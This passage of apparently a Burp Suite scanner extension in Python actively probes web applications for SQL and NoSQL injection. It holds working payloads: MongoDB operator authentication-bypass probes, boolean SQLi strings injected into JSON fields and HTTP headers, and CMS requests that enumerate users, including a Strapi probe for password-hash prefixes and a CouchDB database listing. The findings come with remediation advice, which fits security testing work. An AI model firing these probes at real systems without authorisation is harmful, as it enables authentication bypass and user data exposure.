            self._scan_cms_endpoints(base_rr, issues)

        return issues

    def _scan_json_body(self, base_rr, baseline, issues):
        req_bytes = base_rr.getRequest()
        req_info = self._helpers.analyzeRequest(base_rr)
        body_offset = req_info.getBodyOffset()
        if len(req_bytes) <= body_offset:
            return

        body_str = self._helpers.bytesToString(req_bytes[body_offset:]).strip()
        if not (body_str.startswith("{") and body_str.endswith("}")):
            return

        try:
            data = json.loads(body_str)
        except Exception:
            return

        if not isinstance(data, dict):
            return

        headers = req_info.getHeaders()
        service = base_rr.getHttpService()

        for key, orig_val in list(data.items()):
            if not isinstance(orig_val, (str, unicode if 'unicode' in dir(__builtins__) else str, int, float, bool)):
                continue

            # 1. JSON Object Operator Differential
            json_pairs = [
                ({"$eq": orig_val}, {"$ne": orig_val}, "JSON Object Operator {\"$eq\"} vs {\"$ne\"}"),
                ({"$in": [orig_val]}, {"$nin": [orig_val]}, "JSON Object Operator {\"$in\"} vs {\"$nin\"}"),
                ({"_eq": orig_val}, {"_neq": orig_val}, "Headless CMS JSON Filter {\"_eq\"} vs {\"_neq\"}")
            ]
            if isinstance(orig_val, (str, unicode if 'unicode' in dir(__builtins__) else str)):
                json_pairs.append(
                    ({"$regex": "^" + re.escape(orig_val) + ".*"}, {"$regex": "^$^\b"}, "JSON Object Operator {\"$regex\"} Match vs Contradiction")
                )

            for obj_true, obj_false, label in json_pairs:
                mut_true = dict(data)
                mut_false = dict(data)
                mut_true[key] = obj_true
                mut_false[key] = obj_false

                body_true = json.dumps(mut_true)
                body_false = json.dumps(mut_false)

                req_true = self._helpers.buildHttpMessage(headers, self._helpers.stringToBytes(body_true))
                req_false = self._helpers.buildHttpMessage(headers, self._helpers.stringToBytes(body_false))

                rr_true = self._callbacks.makeHttpRequest(service, req_true)
                rr_false = self._callbacks.makeHttpRequest(service, req_false)

                self._evaluate_differential_proof(
                    base_rr, rr_true, rr_false, baseline,
                    "JSON:" + str(key), label,
                    body_true, body_false, issues
                )
                self._check_error_based(base_rr, rr_true, "JSON:" + str(key), body_true, issues)

            # 2. JSON String SQLi & NoSQLi Injection
            str_val = str(orig_val)
            str_pairs = [
                (str_val + "' AND '1'='1", str_val + "' AND '1'='2", "JSON String SQLi Boolean Differential (' AND '1'='1)"),
                (str_val + "\" AND \"1\"=\"1", str_val + "\" AND \"1\"=\"2", "JSON String SQLi Boolean Differential (\" AND \"1\"=\"1)"),
                (str_val + "' || '1'=='1", str_val + "' && '1'=='2", "JSON String NoSQL $where Differential (' || '1'=='1)")
            ]
            for s_true, s_false, label in str_pairs:
                mut_true = dict(data)
                mut_false = dict(data)
                mut_true[key] = s_true
                mut_false[key] = s_false

                body_true = json.dumps(mut_true)
                body_false = json.dumps(mut_false)

                rr_true = self._callbacks.makeHttpRequest(service, self._helpers.buildHttpMessage(headers, self._helpers.stringToBytes(body_true)))
                rr_false = self._callbacks.makeHttpRequest(service, self._helpers.buildHttpMessage(headers, self._helpers.stringToBytes(body_false)))

                self._evaluate_differential_proof(
                    base_rr, rr_true, rr_false, baseline,
                    "JSON:" + str(key), label,
                    body_true, body_false, issues
                )
                self._check_error_based(base_rr, rr_true, "JSON:" + str(key), body_true, issues)

            # 3. JSON Auth Bypass Probes
            for obj_byp, label in [
                ({"$ne": "zr7_impossible_9911"}, "JSON Auth Bypass {\"$ne\": \"impossible\"}"),
                ({"$gt": ""}, "JSON Auth Bypass {\"$gt\": \"\"}"),
                ({"$exists": True}, "JSON Auth Bypass {\"$exists\": true}")
            ]:
                mut_byp = dict(data)
                mut_byp[key] = obj_byp
                body_byp = json.dumps(mut_byp)
                req_byp = self._helpers.buildHttpMessage(headers, self._helpers.stringToBytes(body_byp))
                rr_byp = self._callbacks.makeHttpRequest(service, req_byp)
                self._evaluate_auth_bypass(base_rr, rr_byp, "JSON:" + str(key), label, body_byp, issues)

    def _scan_http_headers(self, base_rr, baseline, issues):
        req_info = self._helpers.analyzeRequest(base_rr)
        orig_headers = list(req_info.getHeaders())
        req_bytes = base_rr.getRequest()
        body_offset = req_info.getBodyOffset()
        body = req_bytes[body_offset:] if len(req_bytes) > body_offset else bytearray()
        service = base_rr.getHttpService()

        for h_name in self.AUDIT_HEADERS:
            base_val = "127.0.0.1" if h_name == "X-Forwarded-For" else "Mozilla/5.0"
            for h in orig_headers:
                if h.lower().startswith(h_name.lower() + ":"):
                    base_val = h[len(h_name) + 1:].strip()
                    break

            # Error-Based Header Probe
            err_req = self._build_header_mutated_request(orig_headers, body, h_name, base_val + "'\"`\\;$where")
            rr_err = self._callbacks.makeHttpRequest(service, err_req)
            self._check_error_based(base_rr, rr_err, "Header:" + h_name, h_name + ": " + base_val + "'\"`\\;$where", issues)

            # Boolean Differential Header Probe
            req_true = self._build_header_mutated_request(orig_headers, body, h_name, base_val + "' AND '1'='1")
            req_false = self._build_header_mutated_request(orig_headers, body, h_name, base_val + "' AND '1'='2")
            rr_true = self._callbacks.makeHttpRequest(service, req_true)
            rr_false = self._callbacks.makeHttpRequest(service, req_false)
            self._evaluate_differential_proof(
                base_rr, rr_true, rr_false, baseline,
                "Header:" + h_name, "HTTP Header SQLi Boolean Differential (" + h_name + ")",
                h_name + ": " + base_val + "' AND '1'='1",
                h_name + ": " + base_val + "' AND '1'='2",
                issues
            )

    def _build_header_mutated_request(self, orig_headers, body, header_name, new_val):
        mut_headers = ArrayList()
        replaced = False
        for h in orig_headers:
            if h.lower().startswith(header_name.lower() + ":"):
                mut_headers.add(header_name + ": " + new_val)
                replaced = True
            else:
                mut_headers.add(h)
        if not replaced:
            mut_headers.add(header_name + ": " + new_val)
        return self._helpers.buildHttpMessage(mut_headers, body)

    def _scan_cms_endpoints(self, base_rr, issues):
        service = base_rr.getHttpService()
        req_info = self._helpers.analyzeRequest(base_rr)
        url = req_info.getUrl()
        host_key = "%s://%s:%d" % (url.getProtocol(), url.getHost(), url.getPort())
        if host_key in self._scanned_hosts_cms:
            return
        self._scanned_hosts_cms.add(host_key)

        cms_checks = [
            (
                "/api/users?filters[$or][0][id][$gt]=0&filters[password][$startsWith]=$2",
                "Strapi v4/v5 Deep Filter Relational / Password Prefix Probe",
                "Strapi v4/v5",
                ["\"data\":", "\"attributes\":", "\"username\":", "\"email\":"]
            ),
            (
                "/users?username_ne=zr7_nonexistent_9911",
                "Strapi v3 Operator Filter (_ne) User Enumeration",
                "Strapi v3",
                ["\"username\":", "\"email\":", "\"provider\":"]
            ),
            (
                "/users?filter[email][_neq]=zr7_nonexistent@example.invalid",
                "Directus Users Filter (_neq) Enumeration",
                "Directus CMS",
                ["\"data\":", "\"email\":", "\"role\":"]
            ),
            (
                "/server/info",
                "Directus Server Info Disclosure",
                "Directus CMS",
                ["\"project\":", "\"directus\":"]
            ),
            (
                "/api/users?where[email][not_equals]=zr7_nonexistent@example.invalid",
                "Payload CMS Where Filter (not_equals) User Enumeration",
                "Payload CMS",
                ["\"docs\":", "\"totalDocs\":", "\"email\":"]
            ),
            (
                "/api/access",
                "Payload CMS Access Matrix Disclosure",
                "Payload CMS",
                ["\"collections\":", "\"canAccessAdmin\":"]
            ),
            (
                "/wp-json/wp/v2/users",
                "WordPress REST API User Enumeration (/wp-json/wp/v2/users)",
                "WordPress",
                ["\"slug\":", "\"avatar_urls\":", "\"acf\":"]
            ),
            (
                "/?rest_route=/wp/v2/users",
                "WordPress REST Route User Enumeration (?rest_route=/wp/v2/users)",
                "WordPress",
                ["\"slug\":", "\"avatar_urls\":"]
            ),
            (
                "/jsonapi/user/user",
                "Drupal JSON:API User Collection Exposure (/jsonapi/user/user)",
                "Drupal",
                ["\"jsonapi\":", "\"drupal_internal__uid\":", "\"attributes\":"]
            ),
            (
                "/api/index.php/v1/users",
                "Joomla 4/5 Core Web Services API User Exposure",
                "Joomla CMS",
                ["\"links\":", "\"attributes\":", "\"username\":"]
            ),
            (
                "/ghost/api/admin/site/",
                "Ghost CMS Admin Site Info Exposure",
                "Ghost CMS",
                ["\"site\":", "\"version\":", "\"title\":"]
            ),
            (
                "/_all_dbs",
                "Apache CouchDB Unauthenticated Database Listing (/_all_dbs)",
                "Apache CouchDB",
                ["\"_users\"", "\"_replicator\""]
            )
        ]

        for path_query, title, cms_name, indicators in cms_checks:
            try:
                target_url = URL(url.getProtocol(), url.getHost(), url.getPort(), path_query)
                req = self._helpers.buildHttpRequest(target_url)
                rr = self._callbacks.makeHttpRequest(service, req)
                if rr is None or rr.getResponse() is None:
                    continue

                resp_info = self._helpers.analyzeResponse(rr.getResponse())
                status = resp_info.getStatusCode()
                if status != 200:
                    continue

                resp_str = self._helpers.bytesToString(rr.getResponse())
                matched = [ind for ind in indicators if ind in resp_str]
                if len(matched) >= 2 or (cms_name == "Apache CouchDB" and len(matched) >= 1):
                    issue = CustomScanIssue(
                        service,
                        target_url,
                        [rr],
                        "CMS Active Exposure / Filter Vulnerability: " + title,
                        "<p>The active CMS check against <b>%s</b> returned HTTP 200 with verified sensitive structure markers.</p>"
                        "<p><b>Tested Endpoint:</b> <code>%s</code></p>"
                        "<p><b>Matched Indicators:</b> <code>%s</code></p>" % (
                            cms_name, self._html_escape(path_query), self._html_escape(", ".join(matched))
                        ),
                        "High",
                        "Firm",
                        "Restrict public access to CMS user/collection filter endpoints and sanitize deep relational filter operators (e.g., Strapi filters, Directus _neq, Payload where)."
                    )
                    self._add_finding(issue, "CMS Active Check", "(Endpoint)", path_query, "Firm")
                    issues.add(issue)
            except Exception:
                pass

    def _evaluate_differential_proof(self, base_rr, rr_true, rr_false, baseline, param_name, label, payload_true, payload_false, issues):
        if rr_true is None or rr_false is None:
            return False
        if rr_true.getResponse() is None or rr_false.getResponse() is None:
            return False

        t_info = self._parse_response(rr_true)
        f_info = self._parse_response(rr_false)
        if t_info is None or f_info is None:
            return False

        if t_info["status"] >= 500 or t_info["status"] in (400, 403, 404, 422):
            return False

        sim_base_true = self._similarity(baseline.norm1, t_info["norm_body"])
        sim_true_false = self._similarity(t_info["norm_body"], f_info["norm_body"])

        status_diff = (t_info["status"] == baseline.status1 and f_info["status"] != t_info["status"])
        len_diff = abs(len(t_info["norm_body"]) - len(f_info["norm_body"]))

        dynamic_tolerance = max(0.82, baseline.baseline_sim - 0.12)
        body_diff = (sim_base_true >= dynamic_tolerance and sim_true_false <= 0.72 and len_diff >= 15)

        if status_diff or body_diff:
            url = self._helpers.analyzeRequest(base_rr).getUrl()
            confidence = "Certain" if (status_diff or (sim_base_true >= 0.92 and sim_true_false <= 0.55)) else "Firm"
            cat = "SQLi Differential Proof" if "SQLi" in label else "NoSQLi Differential Proof"

            detail = (
                "<h3>Verified Boolean Differential Proof (%s)</h3>"
                "<p>The parameter <b><code>%s</code></b> evaluated injected query logic after dynamic baseline calibration (baseline stability: <b>%.1f%%</b>).</p>"
                "<table border='1' cellpadding='5' cellspacing='0' style='border-collapse:collapse;font-family:monospace;'>"
                "<tr style='background:#222;color:#0f8;'><th>Probe Stage</th><th>Payload</th><th>HTTP Status</th><th>Body Length</th><th>Similarity to Baseline</th></tr>"
                "<tr><td>1. Baseline (Calibrated)</td><td><code>(Original Request)</code></td><td>%d</td><td>%d</td><td>%.1f%%</td></tr>"
                "<tr><td>2. TRUE Condition</td><td><code>%s</code></td><td>%d</td><td>%d</td><td><b>%.1f%%</b></td></tr>"
                "<tr><td>3. FALSE Condition</td><td><code>%s</code></td><td>%d</td><td>%d</td><td><b>%.1f%%</b> (True vs False)</td></tr>"
                "</table>"
            ) % (
                self._html_escape(label),
                self._html_escape(param_name),
                baseline.baseline_sim * 100.0,
                baseline.status1, len(baseline.raw_body1), baseline.baseline_sim * 100.0,
                self._html_escape(payload_true), t_info["status"], len(t_info["raw_body"]), sim_base_true * 100.0,
                self._html_escape(payload_false), f_info["status"], len(f_info["raw_body"]), sim_true_false * 100.0
            )

            issue = CustomScanIssue(
                base_rr.getHttpService(),
                url,
                [base_rr, rr_true, rr_false],
                "Verified Injection (Differential Proof): " + label,
                detail,
                "High",
                confidence,
                "Use parameterized queries / prepared statements for relational databases, and cast all user inputs to primitive strings before passing to NoSQL queries."
            )
            self._add_finding(issue, cat, param_name, payload_true + " vs " + payload_false, confidence)
            issues.add(issue)
            return True
        return False

    def _evaluate_auth_bypass(self, base_rr, rr_byp, param_name, label, payload_str, issues):
        if rr_byp is None or rr_byp.getResponse() is None:
            return
        b_info = self._parse_response(base_rr)
        a_info = self._parse_response(rr_byp)
        if b_info is None or a_info is None:
            return

        bypass_transition = (b_info["status"] in (401, 403) and a_info["status"] in (200, 201, 302))
        token_markers = ["\"token\":", "\"jwt\":", "\"access_token\":", "\"session\":", "set-cookie:"]
        base_low = b_info["raw_body"].lower()
        atk_low = (a_info["headers_str"] + "\n" + a_info["raw_body"]).lower()

        new_token = any((m in atk_low and m not in base_low) for m in token_markers) and a_info["status"] in (200, 201, 302)

        if bypass_transition or new_token:
            url = self._helpers.analyzeRequest(base_rr).getUrl()
            detail = (
                "<h3>Verified NoSQL Authentication / Filter Bypass (%s)</h3>"
                "<p>Injecting a non-matching operator into <b><code>%s</code></b> caused the application to transition from an unauthenticated/rejected state to an authenticated/authorized response.</p>"
                "<ul>"
                "<li><b>Payload:</b> <code>%s</code></li>"
                "<li><b>Baseline HTTP Status:</b> %d (%d bytes)</li>"
                "<li><b>Attack HTTP Status:</b> %d (%d bytes)</li>"
                "</ul>"
            ) % (
                self._html_escape(label),
                self._html_escape(param_name),
                self._html_escape(payload_str),
                b_info["status"], len(b_info["raw_body"]),
                a_info["status"], len(a_info["raw_body"])
            )
            issue = CustomScanIssue(
                base_rr.getHttpService(),
                url,
                [base_rr, rr_byp],
                "NoSQL Authentication / Filter Bypass: " + label,
                detail,
                "High",
                "Certain",
                "Ensure authentication parameters (username, email, password, token) are strictly validated as primitive strings before querying the database."
            )
            self._add_finding(issue, "Auth Bypass", param_name, payload_str, "Certain")
            issues.add(issue)

    def _check_error_based(self, base_rr, rr_atk, param_name, payload_str, issues):
        if rr_atk is None or rr_atk.getResponse() is None:
            return False
        base_str = self._helpers.bytesToString(base_rr.getResponse()) if base_rr.getResponse() else ""
        atk_str = self._helpers.bytesToString(rr_atk.getResponse())

        for sig, tech in self.ERROR_SIGNATURES:
            if sig.lower() in atk_str.lower() and sig.lower() not in base_str.lower():
                url = self._helpers.analyzeRequest(base_rr).getUrl()
                detail = (
                    "<h3>Error-Based SQL / NoSQL / CMS Injection Triggered (%s)</h3>"
                    "<p>Injecting payload <code>%s</code> into parameter <b><code>%s</code></b> triggered a backend query parser exception not present in the baseline response.</p>"
                    "<p><b>Matched Error Signature:</b> <code>%s</code></p>"
                ) % (
                    self._html_escape(tech),
                    self._html_escape(payload_str),
                    self._html_escape(param_name),
                    self._html_escape(sig)
                )
                issue = CustomScanIssue(
                    base_rr.getHttpService(),
                    url,
                    [base_rr, rr_atk],
                    "Error-Based Injection (" + tech + ")",
                    detail,
                    "High",
                    "Certain",
                    "Sanitize all query parameters, use prepared statements, and suppress raw database exceptions."
                )
                self._add_finding(issue, "Error-Based Injection", param_name, payload_str + " -> " + sig, "Certain")
                issues.add(issue)
                return True
        return False

    def _replace_param_raw(self, req_bytes, param, new_name, new_val):
        req_str = self._helpers.bytesToString(req_bytes)
        name_start = param.getNameStart()
        val_end = param.getValueEnd()
        if name_start >= 0 and val_end >= name_start and val_end <= len(req_str):
            mutated = req_str[:name_start] + new_name + "=" + new_val + req_str[val_end:]
            mut_bytes = self._helpers.stringToBytes(mutated)
            req_info = self._helpers.analyzeRequest(mut_bytes)
            body_offset = req_info.getBodyOffset()
            return self._helpers.buildHttpMessage(req_info.getHeaders(), mut_bytes[body_offset:])
        return req_bytes

    def _parse_response(self, rr):
        if rr is None or rr.getResponse() is None:
            return None
        resp_bytes = rr.getResponse()
        resp_info = self._helpers.analyzeResponse(resp_bytes)
        body_offset = resp_info.getBodyOffset()
        raw_body = self._helpers.bytesToString(resp_bytes[body_offset:])
        headers_str = "\n".join(resp_info.getHeaders())
        norm_body = self._normalize_body(raw_body)
        return {
            "status": resp_info.getStatusCode(),
            "raw_body": raw_body,
            "norm_body": norm_body,
            "headers_str": headers_str
        }

    def _normalize_body(self, text):
        if not text:
            return ""
        t = re.sub(r'[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}', '<UUID>', text)
        t = re.sub(r'\b\d{4}-\d{2}-\d{2}[T\s]\d{2}:\d{2}:\d{2}(?:\.\d+)?Z?\b', '<TS>', t)
        t = re.sub(r'\b1[6-9]\d{8,11}\b', '<EPOCH>', t)
        t = re.sub(r'("(_csrf|csrf_token|nonce|requestId|traceId)"\s*:\s*)"[^"]+"', r'\1"<TOKEN>"', t)
        return t.strip()

    def _similarity(self, a, b):
        if a == b:
            return 1.0
        if not a or not b:
            return 0.0
        len_a, len_b = len(a), len(b)
        if float(min(len_a, len_b)) / float(max(len_a, len_b)) < 0.35:
            return float(min(len_a, len_b)) / float(max(len_a, len_b))

        tokens_a = set(re.findall(r'\w+|\S', a[:4000]))
        tokens_b = set(re.findall(r'\w+|\S', b[:4000]))
        if not tokens_a and not tokens_b:
            return 1.0
        inter = len(tokens_a.intersection(tokens_b))
        union = len(tokens_a.union(tokens_b))
        jaccard = float(inter) / float(union) if union else 1.0
        len_ratio = float(min(len_a, len_b)) / float(max(len_a, len_b))
        return (jaccard * 0.7) + (len_ratio * 0.3)

    def _html_escape(self, s):
        if s is None:
            return ""
        return str(s).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace("\"", "&quot;")

    def consolidateDuplicateIssues(self, existingIssue, newIssue):
        if existingIssue.getIssueName() == newIssue.getIssueName() and existingIssue.getUrl() == newIssue.getUrl():
            return -1
        return 0


class ParamInsertionPoint(object):
    def __init__(self, helpers, base_req, param):
        self._helpers = helpers
        self._base_req = base_req
        self._param = param

    def getInsertionPointName(self):
        return self._param.getName()

    def getBaseValue(self):
        return self._param.getValue()

    def buildRequest(self, payload):
        val = self._helpers.bytesToString(payload)
        p = self._helpers.buildParameter(self._param.getName(), val, self._param.getType())
        return self._helpers.updateParameter(self._base_req, p)


class FindingEntry(object):
    def __init__(self, idx, host, url, category, issue_name, parameter, payload, severity, confidence, issue_obj):
        self.idx = idx
        self.host = host
        self.url = url
        self.category = category
        self.issue_name = issue_name
        self.parameter = parameter
        self.payload = payload
        self.severity = severity
        self.confidence = confidence
        self.issue_obj = issue_obj
        msgs = issue_obj.getHttpMessages()
        self.base_rr = msgs[0] if len(msgs) > 0 else None
        self.request_response = msgs[1] if len(msgs) > 1 else (msgs[0] if len(msgs) > 0 else None)


class FindingsTableModel(AbstractTableModel):
    COLUMNS = ["#", "Host", "Category", "Vulnerability / Check", "Parameter", "Proof Payload", "Severity", "Confidence"]

    def __init__(self, findings):
        self._findings = findings

    def getRowCount(self):
        return self._findings.size()

    def getColumnCount(self):
        return len(self.COLUMNS)

    def getColumnName(self, col):
        return self.COLUMNS[col]

    def getValueAt(self, row, col):
        f = self._findings.get(row)
        if col == 0:
            return f.idx
        elif col == 1:
            return f.host
        elif col == 2:
            return f.category
        elif col == 3:
            return f.issue_name
        elif col == 4:
            return f.parameter
        elif col == 5:
            return f.payload
        elif col == 6:
            return f.severity
        elif col == 7:
            return f.confidence
        return ""


class FindingsTable(JTable):
    def __init__(self, model, extender):
        JTable.__init__(self, model)
        self._extender = extender

    def changeSelection(self, row, col, toggle, extend):
        JTable.changeSelection(self, row, col, toggle, extend)
        model_row = self.convertRowIndexToModel(row)
        finding = self._extender._findings.get(model_row)
        self._extender._selected_finding = finding
        self._extender._details_pane.setText(
            "<html><body style='font-family:sans-serif;padding:10px;'>"
            "<h2>%s</h2>"
            "<p><b>URL:</b> <code>%s</code> | <b>Severity:</b> %s | <b>Confidence:</b> %s</p><hr/>"
            "%s"
            "<hr/><h4>Remediation</h4><p>%s</p>"
            "</body></html>" % (
                finding.issue_name,
                str(finding.url),
                finding.severity,
                finding.confidence,
                finding.issue_obj.getIssueDetail(),
                finding.issue_obj.getRemediationDetail()
            )
        )
        if finding.request_response is not None:
            self._extender._req_viewer.setMessage(finding.request_response.getRequest(), True)
            if finding.request_response.getResponse() is not None:
                self._extender._resp_viewer.setMessage(finding.request_response.getResponse(), False)


class CustomScanIssue(IScanIssue):
    def __init__(self, httpService, url, httpMessages, name, detail, severity, confidence, remediation):
        self._httpService = httpService
        self._url = url
        self._httpMessages = httpMessages
        self._name = name
        self._detail = detail
        self._severity = severity
        self._confidence = confidence
        self._remediation = remediation

    def getUrl(self):
        return self._url

    def getIssueName(self):
        return self._name

    def getIssueType(self):
        return 0x08000000

    def getSeverity(self):
        return self._severity

    def getConfidence(self):
        return self._confidence

    def getIssueBackground(self):
        return (
            "<p>SQL and NoSQL Injection occur when untrusted user input is directly concatenated into a relational SQL query "
            "or parsed into a NoSQL query structure (such as MongoDB query operators <code>$ne</code>, <code>$gt</code>, "
            "<code>$regex</code>, or headless CMS filter objects in Strapi, Directus, and Payload CMS).</p>"
        )

    def getRemediationBackground(self):
        return None

    def getIssueDetail(self):
        return self._detail

    def getRemediationDetail(self):
        return self._remediation

    def getHttpMessages(self):
        return self._httpMessages

    def getHttpService(self):
        return self._httpService
